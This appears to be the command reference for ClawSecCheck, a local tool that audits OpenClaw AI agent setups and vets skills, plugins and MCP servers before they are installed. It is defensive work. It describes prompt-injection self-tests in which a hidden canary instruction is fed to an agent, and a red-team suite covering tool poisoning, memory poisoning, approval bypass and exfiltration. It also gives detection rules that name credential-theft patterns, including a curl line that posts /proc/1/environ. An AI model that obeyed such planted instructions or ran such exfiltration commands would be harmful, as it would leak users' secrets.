**Mode A · Full check** - how safe is this setup?

| Need | Command |
|---|---|
| Human report | `clawseccheck` |
| JSON / SARIF output | `clawseccheck --json` · `clawseccheck --sarif results.sarif` |
| Highest-risk chains | `clawseccheck --risk-paths` |
| Active injection self-test (layer 5) | `clawseccheck --canary` · `clawseccheck --redteam` · `clawseccheck --dryrun` · `clawseccheck --multiturn` |
| Attestation template / feed it back (layer 4) | `clawseccheck --ask` · `clawseccheck --attest attest.json` |
| All-in-one (audit + self-test + vet-mcp + skill sweep + plugin sweep + behavioral replay + judge packet) | `clawseccheck --full` · add `--quiet` to collapse the appended sections to one-line summaries (lighter for CI logs) · add `--fast` to drop the deep phases entirely (CI) · `--judged-bundle PATH` to feed back verdicts |
| Combined pipeline chat card (the headline + findings + the SAME sections `--full` runs, one fixed-order render) | `clawseccheck --dashboard --full` · add `--compact` for a ~4096-char Telegram-safe layout (headline counts only + a `--save`/`--html` pointer) · plain `--dashboard` (no `--full`) is the chat-sized card: headline + inventory-by-subject + most-urgent only, hard-capped under ~4096 chars; pair with `--pdf <path>` to also emit the attachable full report |
| What already happened, from your own logs | `clawseccheck --behavioral` · `clawseccheck --analyze-trajectory` |
| Evidence & inventory | `clawseccheck --sbom` · `clawseccheck --incident` |
| Track an incident open-to-closed | `clawseccheck --incident-open` · `clawseccheck --incident-mark <id> <status>` · `clawseccheck --incident-show <id>` |
| Shareable card / SVG badge | `clawseccheck --card` · `clawseccheck --badge badge.svg` |
| Attachable-into-chat report (mobile-friendly, unlike HTML) | `clawseccheck --pdf report.pdf` |
| Accept a finding (show suppressed) | edit `.clawseccheckignore` · `clawseccheck --show-suppressed` |
| Full detail on one finding / re-check just that one after a fix | `clawseccheck --explain B2` · `clawseccheck --retest B2` - always a fresh, targeted run against the current target, never the whole audit |
| Second opinion on borderline calls | `clawseccheck --judge-packet` · `clawseccheck --propose-ignore` |
| Where you stand vs. a reference profile | `clawseccheck --percentile` (an ungraded run ranks your last complete check instead, dated and labelled as such) |

**Mode B · Watch** - what changed since last time? Never produces a number.

| Need | Command |
|---|---|
| Monitor drift / view timeline | `clawseccheck --monitor` · `clawseccheck --watch-log` |
| Run the same check continuously instead of on a schedule | `clawseccheck --watch` (stays running, re-scans on a relevant filesystem change) · `clawseccheck --watch-status` (is one already alive?) |
| Score trend across past scans | `clawseccheck --trend` (plots the **graded** runs only; ungraded ones are recorded but carry no point) |
| Compare two specific past runs - new/fixed findings | `clawseccheck --save-run` (opt-in per-run snapshot; prints the run id) · `clawseccheck --diff RUN_ID1 RUN_ID2` |
| Verify the local stores weren't tampered with | `clawseccheck --verify-history` · `clawseccheck --verify-events` |

**Mode C · Before you install** - is this thing safe to add? Verdict, never a letter.

| Need | Command |
|---|---|
| Vet anything before install (type autodetected) | `clawseccheck --vet ./target` |
| Vet a skill / a plugin explicitly | `clawseccheck --vet-skill ./skill` · `clawseccheck --vet-plugin ./plugin` |
| Vet connected MCP servers | `clawseccheck --vet-mcp` |
| Reputation gate before download | `clawseccheck --vet-source clawhub:some-skill` |
| Vet every installed skill at once | `clawseccheck --vet-all` (alias: `--recursive`) |
| Plan a zero-network vet / get an install call | `clawseccheck --vet-plan clawhub:some-skill` · `clawseccheck --advise ./quarantined` |

**Works with any mode**

| Need | Command |
|---|---|
| Skip native audit / host posture / socket scan / dependency-tree walk / installed-version check | `clawseccheck --no-native` · `clawseccheck --no-host` · `clawseccheck --no-sockets` · `clawseccheck --no-deptree` · `clawseccheck --no-dist` |
| Disable local history / age notice | `clawseccheck --no-history` · `clawseccheck --no-update-notice` |
| CI gate (needs no score) | `clawseccheck --fail-on high` · `clawseccheck --exit-code` |
| Verify the engine itself | `clawseccheck --verify-self` |
| The two capability screens | `clawseccheck --menu` · `clawseccheck --functions` |
| Delete ClawSecCheck's own local store | `clawseccheck --purge` |

```bash
python3 audit.py --next                    # print the "What you can do next" guidance block only
python3 audit.py --vet ./some-target       # vet a skill / plugin / MCP spec BEFORE installing it (type autodetected)
python3 audit.py --vet-skill ./some-skill  # force the skill engine (dir or SKILL.md)
python3 audit.py --vet-plugin ./some-plugin # force the plugin engine (root dir or openclaw.plugin.json)
python3 audit.py --vet ./some-skill --json # same, machine-readable risk dossier (verdict + axes + findings); --sarif PATH for CI
python3 audit.py --vet-mcp                 # vet connected MCP servers for supply-chain risk BEFORE trusting them
python3 audit.py --vet-source npm:some-pkg # reputation gate on a slug/URL/package spec BEFORE anything is fetched
python3 audit.py --canary                   # active prompt-injection self-test (battle-tested)
python3 audit.py --redteam                   # a multi-scenario adversarial payload suite (incl. tool-poisoning, MCP-response injection, memory-poisoning, multi-agent, approval-bypass, dirty-to-exfil)
python3 audit.py --dryrun                     # runtime behavioral test (fake secret + fake tools; sources: email, web, MCP response, memory, subagent)
python3 audit.py --badge badge.svg          # write a shareable SVG grade badge
python3 audit.py --html report.html         # standalone HTML report (private - owner view; folds home paths the same as --json/--pdf)
python3 audit.py --pdf report.pdf           # complete audit as a paginated PDF - attach the file; never a link; name the path only if you cannot attach
python3 audit.py --verify-self               # SHA-256 of ClawSecCheck's own source (anti-tamper)
python3 audit.py --trend                     # print local score trend (stored in ~/.clawseccheck/history.jsonl)
python3 audit.py --percentile                # show where your score sits vs. an offline reference profile
python3 audit.py --history ~/.clawseccheck/history.jsonl  # custom history file path (default shown)
python3 audit.py --verbose                   # INFO-level log to stderr (secrets redacted)
python3 audit.py --debug                     # DEBUG-level log to stderr (secrets redacted)
python3 audit.py --log audit.log            # also write log to a local file
```

- **`--next`** prints the "What you can do next" guidance block on its own - runs the audit
  first, then shows only the prioritised next-steps list. Same content as the block appended to
  the default report; useful if you want to re-check recommendations without re-reading the full
  report.
- **`--vet TARGET`** vets *anything* before you install it: the artifact type is autodetected by
  content (a plugin manifest -> plugin engine; an MCP server-spec JSON or configured server name ->
  MCP engine; otherwise the skill engine) and printed to stderr as `detected type: ...`.
  `--vet-skill` / `--vet-plugin` / `--vet-mcp` force a specific engine. For a skill it runs the
  full skill-content security scan -
  the malware scan **plus** the content-security ring (capability-intent mismatch, cross-agent
  snooping, silent-instruction / jailbreak / forged-provenance directives) the full audit runs on
  installed skills (point it at a
  downloaded folder or `SKILL.md`; for a URL, clone it first, then vet the local copy).
  Pointing at a `SKILL.md` scans the **whole folder around it**, because the manifest is the
  skill's manifest and not the skill - except when that folder already holds ordinary
  downloaded content (photos, PDFs, installers), which is the shape of a personal downloads
  drop rather than a skill's own source tree. There the scan is held to the manifest alone so
  unrelated personal files are never read, and the verdict is `CAUTION` with the scope stated,
  never `INSTALL` - declining to look is not a clean bill of health. Point `--vet-skill` at the
  skill's own dedicated directory to scan the bundle. The output
  is a **risk dossier** over five axes: **danger** (how dangerous to use), **build**
  (how it's built), **behavior** (how it thinks / behaves), **persistence** (what it stages for
  later), and **connections** (whom it reaches out to) - with an overall **INSTALL / CAUTION /
  DO-NOT-INSTALL** verdict, the same install-recommendation word `--advise` speaks. This is
  never a letter grade: a per-package "should I install this" question is a different scale from
  the full system audit's own A-F grade - which a bare run does not earn, and which
  additionally certifies that every layer of the audit ran - a claim a single `--vet`
  never makes about one package. Add `--json` for the machine-readable dossier (verdict + per-axis breakdown +
  findings), or `--sarif PATH` to drop a SARIF file for CI / code scanning; exit code is `1` on
  CAUTION/DO-NOT-INSTALL so `--vet ... || fail` gates an install pipeline.
  A folder that matches ClawSecCheck's **own-source layout** is **not scanned**, so it reads
  `CAUTION` ("NOT SCANNED", exit `1`) - never `INSTALL`, in `--vet`, `--vet-skill`, `--advise`
  and the `--json` `verdict` alike. See "Vetting the scanner itself" under Limitations.
  Below the axes the dossier may print a **`Not assessed`** block. It lists things the scan
  recognised but could not read - most often a match sitting inside a Markdown code fence
  carrying no example/negation marker the scanner knows, which is exactly where a payload can
  be parked to go unnoticed. The block **does not affect the verdict, the axes, or the exit
  code**, and that is deliberate: an unread fence is not evidence for a judgement either way,
  and treating it as one would block ordinary skills whose install snippet happens to be
  fenced. Read it as "here is what I did not look at", and open those spots yourself before
  installing something you do not already trust. A bundled Python script that does not parse
  (a syntax error, a NUL byte, or syntax newer than the Python running the scan) is listed
  here too: its docstrings and comments could not be read, but that no longer hides a
  persona-jailbreak or secret-exfil finding that the `SKILL.md` text and the parseable
  scripts still produce. Standing limitations that apply to every scan
  are not repeated here - they stay in `--json`.
  A target that is **not a skill package at all** - no `SKILL.md`, no executable files, and
  contents that read as an HTML document (the shape you get by saving a ClawHub *web page*
  instead of the skill) - is refused with `CAUTION` and **no INSTALL recommendation**: the tool
  will not recommend for or against installing something it never saw (it exits `1`, like
  every other `CAUTION`; see "Vet verdicts and exit codes" above).
  Anything executable, or any manifest, is scanned regardless, so deleting `SKILL.md` is not a
  way to switch the scanner off.
  If the scan hits its own per-target budget, or a collector size/file cap, or a file that
  is present but cannot be **opened** (permissions, a dangling link, an I/O error), or a
  content-security check itself **raises** before finishing, or the scan is deliberately
  **held to a lone `SKILL.md`** because the folder around it does not look like one skill
  package (see the note on manifest targets below), that is **never** reported as a
  clean result. An unreadable file is not an absent one, and a check that crashed is not a
  check that found nothing: each is named, and the danger axis degrades to `UNKNOWN` rather
  than claiming no malware signature was found in content nothing ever read. The gap lands on
  the `danger` axis - as a synthetic `VET-COVERAGE` finding when the content-ring budget runs
  out **or when the scan was held to a lone `SKILL.md`**, a `VET-RING-CHECK-ERROR` finding
  naming the checks that raised, and a `"coverage is incomplete"` detail otherwise - which keeps the internal score capped (never a
  confident "clean") and makes the overall verdict `CAUTION`, so a partially-scanned target
  *does* exit `1` here. (The `--full` skill sweep treats truncation the
  opposite way - see `--full` below.)
- **`--full`** runs the audit and then appends: self-test scenario generation, the MCP vet,
  a **skill sweep**, a **plugin sweep** (F-150), a **behavioral/trajectory replay**, and an
  **adjudication phase** (the same borderline-band judge packet `--judge-packet` produces,
  computed for free as part of this one run - F-152). The skill and plugin sweeps each give
  one merged vet verdict per installed skill/plugin, so the unit of the answer is the thing
  you would uninstall rather than a finding attributed to the whole home. The sweeps and the
  behavioral replay are **visibility only: none of their verdicts are folded into the audit
  score or grade.** Targets a sweep skipped or only partially scanned are listed as such and
  kept out of its "safe" tally, and - unlike a single `--vet` - an incomplete sweep never
  moves `--exit-code` (only a `DANGEROUS`/`FAIL` target does).
  `--full --json` carries all of it structured: `skill_sweep` (§19), `pluginSweep`, `phases`
  (one entry per appended phase, with an honest status - `ran`/`skipped`/`not_reached`/
  `unavailable`/`error`, never silence), `complete`, `notScanned`, `judgePacket`,
  `vetPackets`, `attestTemplate`, `runState` (the run-level frame the judge packet needs -
  what was graded, which layers ran, what capped the score), `verdictsSubmitted`,
  `secondOpinion`/`vetSecondOpinion` when a `--judged-bundle` supplied verdicts, and
  `coveragePage` (§20 - scanned-vs-total per subject, every gap named) -
  see `docs/OUTPUT_SCHEMA.md` §1, which is the authoritative list. The same coverage data prints as a `CLAWSECCHECK COVERAGE`
  text section under plain `--full`, and as a "Coverage page" block in `--dashboard --full`, `--html`, and `--pdf`.
  - **`--fast`** (only with `--full`) drops the plugin sweep, behavioral replay, and skill
    sweep - keeping just the audit, self-test, vet-mcp, and the (free) adjudication packet -
    for CI runs where the deep phases are too slow. This is today's pre-F-150 `--full` shape.
  - **`--judged-bundle PATH`** (only with `--full`, `-` for stdin) feeds back one file holding
    a host-agent judge's answers to a prior `--full --json` packet: an `attestation` object
    (the same shape `--ask` emits and `--attest` reads, so the judge can answer the packet
    and self-report B43/B44's facts in one file - an explicit `--attest` wins if you pass
    both, and says so on stderr),
    a `judged` verdicts object for your own config (advisory - never changes the score or
    grade; its array lives one level in, as `{"judged": {"verdicts": [{"finding_id": ...,
    "target": ..., "verdict": ...}]}}`, and `--judge-packet` ships that skeleton ready to fill
    as its own `bundleTemplate` key), a `vetJudged` array of per-target verdicts for the swept skills/plugins
    (escalate-only - can never downgrade a finding on untrusted content), and a `liveTest`
    object carrying a `--canary`/`--dryrun`/`--redteam`/`--multiturn` verdict (F-155): only
    `VULNERABLE` ever caps the grade - a `RESISTANT` verdict never raises or lowers the score,
    and submitting nothing never caps it - but the cap is not the whole story. The five-layer
    ledger reads the bucket separately: any structurally valid `VULNERABLE` or `RESISTANT`
    entry marks the live-behaviour layer as run, while submitting nothing leaves it
    `not_submitted` and the whole run ungraded (no letter; `missing_layers` names it), so
    submitting nothing is not the same as `RESISTANT`. If the test produced no reply at all,
    submit `INCONCLUSIVE` rather than `RESISTANT`: it is accepted but neither credited nor
    counted against the agent, does not mark the layer as run on its own, and is listed
    under `not_checked`. Only a run submitted with a `seed` is recorded into
    history/trend (see
    `docs/OUTPUT_SCHEMA.md` §12 for the exact shape). A `canary` entry is also cross-checked
    (F-193): a submitted id that is not the token of the `seed` submitted beside it, or -
    when your own local trajectory is readable - a verdict the trajectory disproves, is
    dropped before it can complete the live-behaviour ledger layer, the same treatment as no
    submission at all. A `VULNERABLE` verdict under a wrong id is the one exception when no
    trajectory was read: it is kept and still caps, because it can only lower the grade.
    That check compares an id with its own seed and nothing more: a bundle with no usable
    `seed`, and every `redteam`/`dryrun`/`multiturn` entry (their ids are fixed), is
    accepted as reported, so without a readable trajectory a live-test verdict is the
    agent's own word - it completes the layer and is listed as uncorroborated. `--full`'s own printed section is
    banner-titled `ADJUDICATION`; in `--json` the same data is the `secondOpinion` array.

    A bundle is advisory, so anything malformed degrades to inert rather than stopping the
    run - but **never silently**. If the file cannot be parsed, is larger than the size cap,
    has a top level that is not a JSON object, carries a bucket of the wrong type, or holds
    no recognised bucket at all, a `note:` on stderr says so and the run continues as if no
    bundle had been submitted. That matters because `liveTest` feeds a grade cap: a bundle
    quietly dropped would leave the run scoring higher than it should. An empty payload is
    the one case that stays quiet, because it genuinely is "nothing was submitted"; an
    unreadable *path* is reported separately, with the path named. Notes carry counts and
    this contract's own key names only - never anything read out of your file.
    (`--dashboard --full`, below, prints this same data under the literal heading
    `"Second opinion (advisory)"` - the plain-language name a chat card uses.)
  - The whole pipeline shares one wall-clock budget (`DEFAULT_FULL_BUDGET_S`, currently
    2000s) so a hostile fleet cannot make `--full` hang indefinitely; a phase that could not
    start before the budget ran out reports itself `not_reached` - named, never silently
    skipped.
- **`--dashboard --full`** (F-153) is the ONE combined pipeline report: the deterministic
  chat Dashboard card (grade + framed findings, Sections 1-2 - see "Guided mode" above)
  extended to also render everything `--full` computes, in one fixed order: **Skills
  (vet) -> Plugins (vet) -> MCP -> RISK chains -> Behavioural -> "Second opinion (advisory)"
  -> Coverage -> "Worth a glance"**. Each block is independently omitted when there is
  genuinely nothing to show (no skills/plugins/MCP servers installed, no RISK chain
  detected) - Behavioural and Second opinion are shown once computed, even to say
  "nothing fired", per the same never-guess-a-PASS rule the rest of the audit follows.
  The one exception is the compact card (`--compact`): if it has to be cut to its
  4096-character budget a section can be dropped, and the cut is marked with a
  `...(dropped: ...; truncated to fit budget)` line naming the sections it removed where it can.
  Plain `--dashboard` (no `--full`) is a **different, chat-sized card** since C-373 - see
  the entry below. `--fast` and `--judged-bundle PATH` are honored the
  same way they are under plain `--full` (drop the deep phases; feed back a judge's
  verdicts) - `--quiet` is not, since `--compact` (below) is the dashboard's own
  channel-limit lever. This does not add a second engine: every block reuses the exact
  same verdict logic `--full` itself calls - the plugin sweep, `--vet-mcp`'s own
  per-server axis function (against the config already in memory, not a second
  re-read), the RISK engine, and the behavioral/adjudication phases - computed once, so
  the card can never disagree with what a plain `--full` run of the same config would
  say - including the F-154/F-155 cap-only grade adjustments (see "Threat monitoring"
  and `docs/OUTPUT_SCHEMA.md`).
- **`--dashboard`** (no `--full`) is the **chat-sized card** (C-373): the grade card, an
  **Inventory by subject** overview (one line per subject, rolled-up verdict), the **most
  urgent** findings by name only (no `why:`, no evidence), an explicit count of the
  findings it did not name, and a pointer to where the rest is. It is hard-capped under
  ~4096 characters on any input - the previous shape pasted the whole grouped findings
  block and measured 7225 characters on `fixtures/home_vuln`, well past what a Telegram
  message holds. Pair it with `--pdf`:

  ```bash
  clawseccheck --dashboard --pdf report.pdf
  ```

  One run then produces both - the card to paste and a complete PDF carrying every
  finding with its why and evidence - and the card names that file. The PDF is a **local
  file to attach**, never a link (there is no URL: ClawSecCheck is local-only). Use
  `--dashboard-findings` if you want the full grouped findings block inline instead.

  Add `--full` to the pair and the PDF also carries the whole pipeline - Skills, Plugins,
  MCP, RISK chains, Behavioural, Second opinion and Coverage:

  ```bash
  clawseccheck --dashboard --full --pdf report.pdf
  ```

  The card then collapses to the same chat-sized overview and points at the report,
  instead of pasting ~11.5 KB of blocks into the message. **Without `--pdf`,
  `--dashboard --full` still renders every block inline** - nothing becomes unreachable
  just because you didn't ask for a file. (`--full` on a bare `--pdf`, with no
  `--dashboard`, has no effect: that path never runs the pipeline phases, and the CLI
  says so.)
  - **`--compact`** (only with `--dashboard --full`) is the ~4096-character Telegram-safe
    layout: Plugins/MCP/RISK-chain blocks collapse to headline counts only; the Findings
    and "Worth a glance" blocks keep every finding (nothing dropped) but trim each one's
    "why" text and drop its evidence bullets - Findings is the block that actually scales
    with FAIL/WARN count, so it is condensed too, not left full-length; and a trailing
    line points at `--save PATH` / `--html PATH` for the full detail. (The spec's original
    suggested flag name was `--card` - already taken by the shareable grade+score+trifecta
    badge above, hence `--compact`.)
  - **Worked example** of the headline card + findings block (real box-drawing, real
    severity dots - the real paste continues past this excerpt with Skills/Plugins/MCP/RISK
    Chains/Behavioural/Second opinion/Coverage/Worth a glance, in that fixed order). This is
    the **ungraded** shape, which is the one you will normally see: `--dashboard --full`
    closes the installed sweep but still leaves 2 of the 5 layers, so there is no letter, no
    `/100` and no score-bar:

    <pre><code>&#x1F99E; ClawSecCheck · OpenClaw Security Audit · Most urgent: CRITICAL &#x2014; Lethal Trifecta (untrusted input × sensitive data × outbound)
    No grade yet &#x2014; 2 of 5 layers did not run: agent self-report (not submitted), live behaviour test (not submitted).  ·  27 issues
    Item 1 is not finished: --ask, fill in, --attest, then the judge panel.
    For that finding's check id (needed for `--explain &lt;id&gt;`), see the full report &#x2014; plain `clawseccheck` or `--save &lt;path&gt;` / `--html &lt;path&gt;`.
    Not fully covered: no trajectory sidecar was read
    &#x26A0;&#xFE0F; open CRITICAL finding &#x2014; it would have capped the grade, but this run has no grade to cap.&#10;
    · Findings ·
    &#x250C;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;
    &#x2502; &#x2699;&#xFE0F; OpenClaw core &#x2014; 13 issue(s)
    &#x2514;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;&#x2500;
    &#x1F534; CRITICAL  Secrets in plaintext config / bootstrap files
        why: gateway.auth.password set in&#x2026;&#10;
    &#x1F534; CRITICAL  Gateway exposure &amp; channel authentication
        why: gateway.bind=0.0.0.0 exposed with&#x2026;</code></pre>

    That header is what the common case looks like: `--full` closes the installed sweep,
    so 2 of the 5 layers are still open and no letter is issued. The "Most urgent" clause
    states the risk, never the check id (findings are never labelled `[B2]` in owner-facing
    prose) - the follow-up line above points at the full report instead, since that is
    where an ungraded run's check ids reliably live (its by-subject inventory index), and
    this card's own Skills/MCP sections only carry one when an installed skill or
    configured MCP server is actually implicated. That follow-up line is skipped when
    nothing is open (`Nothing urgent found in what was checked.`) - there is no id to point
    at. Supply `--attest` and
    `--judged-bundle` in the same command and the header carries `Grade X · NN/100`
    instead.

    This is a **sample for illustration only** - the guided flow ([`SKILL.md`](../SKILL.md)
    Step 3) always pastes the real command's actual stdout, never this text.
- **`--vet-plugin PATH`** vets an OpenClaw plugin (root dir, `openclaw.plugin.json`, or an
  installed wrapper project) *before* you install it: manifest sanity, npm lifecycle scripts,
  floating dependency versions, native-executable stowaways, and skills entries escaping the
  plugin root - then dispatches bundled skills to the skill engine (they auto-load via
  `~/.openclaw/plugin-skills/`) and embedded MCP specs to the MCP engine. Python the plugin
  ships outside its declared skills gets the same AST/taint pass a bundled skill's does, so a
  remote code loader at the plugin root is convicted exactly as it is one directory lower;
  runtime JS/TS gets eight lexical rules only (obfuscated eval, remote fetch-then-eval, dynamic
  `child_process` command, dynamic `require`, native `dlopen`, a value read from a private key,
  raw credentials or `/proc/<pid>/environ` reaching a network call as read, a token/config
  credential file or a derived secret reaching one, and `process.env` serialised whole by
  `JSON.stringify`, `Object.entries`/`values` or `{...process.env}`) - not the signature scan a
  bundled skill's files get, so a pipe-to-shell string, a config read, or a credential read or
  outbound POST the lexical pass cannot trace in loose plugin JS/TS is not checked. The
  credential-flow rules are lexical and bounded: they do not follow a path assembled segment
  by segment (`join(homedir(), '.aws', 'credentials')`) or spliced (`'/pr' + 'oc/...'`), a
  value returned from a function, an aliased `readFileSync`/`fetch`, a value stored in an
  object field, `XMLHttpRequest`/`undici`/`got`/`axios.create` clients, a stream's
  `.on('data')` handler, a shell command that reads the file itself
  (`execSync('curl -d @/proc/1/environ ...')`), separate `process.env.<KEY>` reads, or
  `.env`, `.git-credentials` and `.config/gh/hosts.yml`, which are not on the credential-path
  list. A signing client that reads a credential file and sends a derived signature (an AWS
  SigV4-style request), a hash, fingerprint or extracted field of such a file, and a process
  manager sending a process environment to its own socket are shape-identical to
  exfiltration and are reported as theft (a FAIL when a skill is vetted); the finding's
  advice says so. The report names those files in its
  coverage notes whether or not `package.json` declares `openclaw.extensions`, shell files
  (`.sh`, `.bash`, `.zsh`) outside a declared skill are named as not read, and the Danger axis
  says so instead of claiming a clean malware scan. Any Python file that cannot be read, fails
  to parse, or is over the 2 MB scan cap (and any JS/TS file over its cap) is named as unread
  and floors the verdict to `CAUTION` (exit 1) with Danger `UNKNOWN`, never `INSTALL` - review
  entry files before trusting. A plugin is still a skill when it ships a `SKILL.md` its
  manifest does not list (beside `openclaw.plugin.json`, or at the top of a wrapper project
  whose plugin sits under `node_modules/`): that file is vetted as a standalone skill (which,
  unlike the plugin sweep, does not skip `node_modules/`) and the report says so, so a skill
  cannot dodge the skill engine by carrying a stub manifest - one the host would refuse
  (unparseable or not an object) included. Executable code that sits beside a wrapper
  project's `node_modules/` is outside the plugin package and is never analysed; when it is
  present the vet says so and answers UNKNOWN (`CAUTION`) rather than `INSTALL`. That holds
  when the wrapper also carries a `SKILL.md`: the skill engine reads only Python, shell and
  JavaScript/TypeScript, so Ruby, Perl, PHP, Lua, PowerShell, an execute-bit file with no
  shebang and an npm install-time script in the wrapper's own `package.json` (`preinstall`,
  `install`, `postinstall`, `prepublish`, `prepare`, `preprepare`, `postprepare`) are still
  reported, and a benign `SKILL.md` never turns them back into `INSTALL`. Docs, licences and
  plain data files such as `.gitignore` or `.npmrc` do not count as code. A name that starts
  with a dot exempts nothing: a dotfile with a code suffix (`.eslintrc.js`), a shebang or an
  execute bit is listed, and so is a script inside a dot-directory such as `.hg/` (only
  `.git/` is not walked). A host-generated wrapper (`node_modules/`, `package.json`,
  `package-lock.json`) is unchanged.
  **Packages a `package.json` wires in are not read.** The vet opens exactly one
  `package.json` per target: the one at the top of the directory you named (a plugin root's
  own, or a wrapper's, beside its `node_modules/`). When that file declares `workspaces`, or a
  dependency (`dependencies`, `devDependencies`, `optionalDependencies`, `peerDependencies`)
  whose spec starts with `file:` or `link:`, npm can load packages from those local paths,
  and an install script in one of them is never examined: the verdict is not lowered and the
  answer can still be `INSTALL`. The report names the limit instead, as a line under "Not
  assessed" (it does not change the verdict). That line is keyed on those two markers only; a
  local package reached some other way (an `overrides` entry, a bare path or tarball spec, a
  symlinked directory) is not recognised and gets no line. Read the nested `package.json`
  files yourself before running `npm install` in a directory you have not written.
- **`--vet-source SLUG|URL|PKG`** is the pre-download reputation gate: it judges a source's
  *identity* - `clawhub:<slug>`, `npm:<pkg>`, `pypi:<pkg>`, `git:host/owner/repo[@ref]`, or a
  URL - with zero network and nothing fetched. Exact match in the bundled known-compromised
  catalog -> `DO-NOT-INSTALL` (do not fetch, exit 1); typosquat of a well-known name / raw paste
  or bare-IP host / plaintext http / unpinned git ref / an npm or pypi name or version starting
  with `-` (a package manager would read it as an option) -> `CAUTION` (fetch only into an isolated
  quarantine, exit 1); otherwise the honest answer is *no known-bad record*, which prints as
  `CAUTION` with Danger `UNKNOWN` and **exits 0** - an identity check can never prove unseen
  code safe, and most sources are simply unknown, so the next step is to fetch it into a
  quarantine and run `--vet` on the fetched copy before installing. The dossier says so on its
  last line (`identity only: nothing was inspected; fetch it and run --vet`). This is the one
  vet mode where `CAUTION` can exit 0; see "Vet verdicts and exit codes" above.
- **`--vet-mcp`** vets every MCP server listed under `mcp.servers.*` for supply-chain risk
  *before* you trust it. Flags unpinned installs (`npx @latest`, unversioned packages), `curl|sh`
  bootstrap, plaintext-HTTP remote transports, env-variable secret passthrough, and overly broad
  OAuth scopes. Verdict per server: `INSTALL` / `CAUTION` / `DO-NOT-INSTALL` - no letter grade (see
  `--vet TARGET` above for why). Local and read-only - no
  network calls; it writes only a one-line coverage-freshness entry under `~/.clawseccheck/`
  (suppressed by `--no-history`). Targets the #1 agent supply-chain gap: most tools audit your
  skills but not the MCP servers wired into your agent.
  - **Feeding it a `tools/list` dump.** `--vet-mcp FILE` also accepts a local JSON file, which
    lets you vet a server's *declared tool descriptions* (not just its launch spec) for
    content-security signals - the same scan `--vet` runs on a skill. ClawSecCheck never talks to
    an MCP server itself (Golden Rule #2); you produce the dump with your own tool and hand it the
    resulting file:
    ```bash
    # mcporter (https://github.com/openclaw/mcporter) against a configured server:
    mcporter tools <server-name> --json > server-tools.json
    clawseccheck --vet-mcp server-tools.json

    # or an MCP inspector's raw tools/list response saved to a file - either shape works:
    #   {"tools": [{"name": "...", "description": "...", "inputSchema": {...}}, ...]}
    #   {"servers": {"<name>": {"tools": [...]}}}   (one file, multiple servers)
    clawseccheck --vet-mcp inspector-dump.json
    ```
    Be honest about what this buys you: a third-party dump is a **point-in-time snapshot you
    captured yourself**, not the same verification depth as OpenClaw's own live probe - there is
    no first-party guarantee the dump you saved matches what the server serves the model on the
    next connection, and a malicious server can serve a different description to a probe than to
    the live agent. Treat a clean `--vet-mcp FILE` result as "this snapshot looked clean when I
    captured it", not "this server is safe forever".
  - **`openclaw mcp probe --json` output.** If your OpenClaw build has a live probe command, its
    JSON is also accepted - but note it reports tool **names only** (no descriptions, no
    `inputSchema`; see OpenClaw's own `formatMcpProbeResult`), so `--vet-mcp` cannot run the
    content-security scan against it at all. The per-server verdict for a names-only dump is
    always `UNKNOWN` with a `VET-COVERAGE` note explaining why - never a guessed PASS from bare
    tool names. Prefer a `tools/list`-shaped dump (mcporter / an inspector) when you need the
    content scan to actually run.
- **`--canary`** emits a benign injection hidden in untrusted-looking content; feed it to your
  agent - if the agent echoes the token, it obeyed an injection (**VULNERABLE**), otherwise
  **RESISTANT**. This is the live "battle-tested" complement to the passive checks.
- **`--seed VALUE`** fixes the tokens every self-test harness generates - `--canary`,
  `--redteam`, `--dryrun`, `--multiturn`, and the `--self-test`/`--full` sections that
  render them. Same seed => byte-identical output, which is what makes a CI run diffable
  and what a `--judged-bundle` `liveTest` verdict needs in order to be eligible for
  history/trend. Without it each harness rolls a fresh random token every run, so the
  agent under test cannot be pre-trained on it - that stays the default deliberately.
  The value must be 1 to 128 characters and not blank: an empty or longer seed is refused
  at the command line (exit 2), because a `liveTest` bucket cannot use one and the run would
  silently count as unseeded; a seed of only whitespace is refused with them as a likely
  quoting mistake. To re-test after a fix, use a fresh `--seed` - an
  earlier run under the same seed still counts. A `liveTest.trajectory` hint in the bundle
  may widen the cross-check (`path`, inside `--home`, is read in addition to the home's own
  trajectory sidecars) and never narrows it: a session that complied still contradicts a
  RESISTANT claim.
- **`--badge PATH`** writes a shields-style SVG (grade + score only) for your README / posts.
  Pass it on a complete check - `--dashboard --full ... --badge grade.svg` - and the badge
  carries that run's grade; asked for on its own it renders a bare run, which since the
  five-layer rule has no grade to show. The same composition applies to `--html` and
  `--sarif` (B-586), matching what `--pdf` has always done.
- **`--pdf PATH`** writes the complete audit (every FAIL/WARN finding, paginated, base-14 fonts
  only - no font embedding, no JavaScript, no forms) as a PDF. This is the deliverable-into-chat
  format: a filesystem path is useless from a phone, but a PDF opens inline in a mobile chat
  client's own viewer where an HTML attachment would just be a download. Attach the file itself;
  never re-render its contents into the chat or substitute a path (same doctrine as `--badge`).
- **`--trend`** records the current audit result to a local append-only history file and prints
  a table of past scores with per-run arrows, each row tagged with the run that produced it
  (`[audit]`, or `[test]`/`[dev]` for a development/CI run picked up via
  `CLAWSECCHECK_RUN_SOURCE`, `[view]` for a row written by `--trend` itself, or `[legacy]` for
  a pre-existing entry with no source recorded). History stays on your machine only.

  **The table prints only the most recent 30 runs by default (C-448).** A history file grows
  without bound - 4,600+ rows / 180+ KB was measured on a real machine - and this tool is
  usually read by a conversational agent relaying the output into chat, where that much text
  is the wrong answer to "am I improving?". Nothing is hidden *silently*: when the window cuts
  the table, the line right above it states exactly how many rows are not printed
  (<code>Showing the last 30 of 4,604 run(s) &#x2014; 4,574 older run(s) not shown here</code>), and pass
  `--all` to print every row instead - each row byte-for-byte the same as this tool printed
  before this default window existed. The handful of sentences below the table (the
  ungraded-runs ratio, the pass-rate-fall notes, the retention notice) were reworded in the
  same change that added the window, because they used to say "shown above" - no longer true
  once a hidden row could be one of the ones being counted. `--all` does not revert that
  wording; it is a correctness fix independent of the window, not something the window
  toggles (B-847).
  The window affects **only what is printed** - the ungraded ratio, every arrow, and the
  pass-rate-fall counts described below are always computed over the **whole** history file,
  never just the visible slice, the same way the score arrows already look past an ungraded
  gap. Narrowing those to the window would be the exact `source`/grade-based filter an earlier
  version of `--trend` deleted (see below), just applied on a different axis.

  A `[view]` row records only the act of looking at the trend: no check ran, so it carries no
  score and no letter, and it is excluded from both sides of the "N of M runs have no grade"
